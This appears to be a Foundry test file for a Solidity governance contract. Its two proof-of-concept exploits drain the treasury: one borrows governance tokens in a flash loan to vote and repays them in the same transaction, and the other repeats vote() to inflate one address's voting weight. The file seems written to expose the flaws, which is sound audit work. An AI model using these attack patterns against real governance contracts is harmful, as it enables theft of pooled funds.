// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract MockToken is IERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
    function approve(address s, uint256 amt) external returns (bool) { allowance[msg.sender][s] = amt; return true; }
    function transfer(address to, uint256 amt) external returns (bool) { balanceOf[msg.sender] -= amt; balanceOf[to] += amt; return true; }
    function transferFrom(address f, address to, uint256 amt) external returns (bool) { allowance[f][msg.sender] -= amt; balanceOf[f] -= amt; balanceOf[to] += amt; return true; }
}

interface IFlash { function onFlashLoan(uint256 amt) external returns (bool); }

contract Lender {
    MockToken asset;
    constructor(MockToken _a) { asset = _a; }
    function flashLoan(uint256 amt) external {
        uint256 before = asset.balanceOf(address(this));
        asset.transfer(msg.sender, amt);
        require(IFlash(msg.sender).onFlashLoan(amt), "callback");
        require(asset.balanceOf(address(this)) >= before, "not repaid");
    }
}

contract Borrower is IFlash {
    MockToken gov; Protocol p; Lender lender; MockToken treasury;
    uint256 public id;
    constructor(MockToken _g, Protocol _p, Lender _l, MockToken _t) {
        gov = _g; p = _p; lender = _l; treasury = _t;
    }
    function attack() external {
        id = p.propose(address(treasury), abi.encodeWithSignature("transfer(address,uint256)", address(this), 100e18));
        lender.flashLoan(1_000_000e18);
    }
    function onFlashLoan(uint256 amt) external returns (bool) {
        gov.approve(address(p), amt);
        p.vote(id, true);
        gov.transfer(address(lender), amt);   // repaid in the same transaction
        return true;
    }
}

contract ResidualTest is Test {
    function test_borrowedVoteSurvivesTimelock() public {
        MockToken G = new MockToken();
        MockToken T = new MockToken();
        Protocol p = new Protocol(address(G), address(T), 500_000e18);
        Lender lender = new Lender(G);
        G.mint(address(lender), 1_000_000e18);
        T.mint(address(p), 100e18);
        Borrower atk = new Borrower(G, p, lender, T);

        vm.warp(1_700_000_000);
        uint256 start = T.balanceOf(address(atk));
        atk.attack();                       // borrow -> vote -> repay, one tx
        vm.warp(block.timestamp + 2 days + 1);
        p.execute(atk.id());

        emit log_named_uint("borrower treasury", T.balanceOf(address(atk)));
        assertGt(T.balanceOf(address(atk)) - start, 90e18, "a repaid flash loan still carried quorum");
    }

    function test_repeatVoteInflatesVotes() public {
        MockToken G = new MockToken();
        MockToken T = new MockToken();
        Protocol p = new Protocol(address(G), address(T), 10e18);
        T.mint(address(p), 100e18);
        address attacker = address(0xA11CE);
        G.mint(attacker, 1e18);
        uint256 id = p.propose(address(T), abi.encodeWithSignature("transfer(address,uint256)", attacker, 100e18));

        vm.startPrank(attacker);
        G.approve(address(p), 1e18);
        for (uint256 i = 0; i < 20; i++) p.vote(id, true);   // 1e18 balance counted 20x
        vm.stopPrank();
        vm.warp(block.timestamp + 2 days + 1);
        p.execute(id);
        emit log_named_uint("treasury stolen", T.balanceOf(attacker));
        assertEq(T.balanceOf(attacker), 100e18, "one address inflated votes by repeating vote()");
    }
}
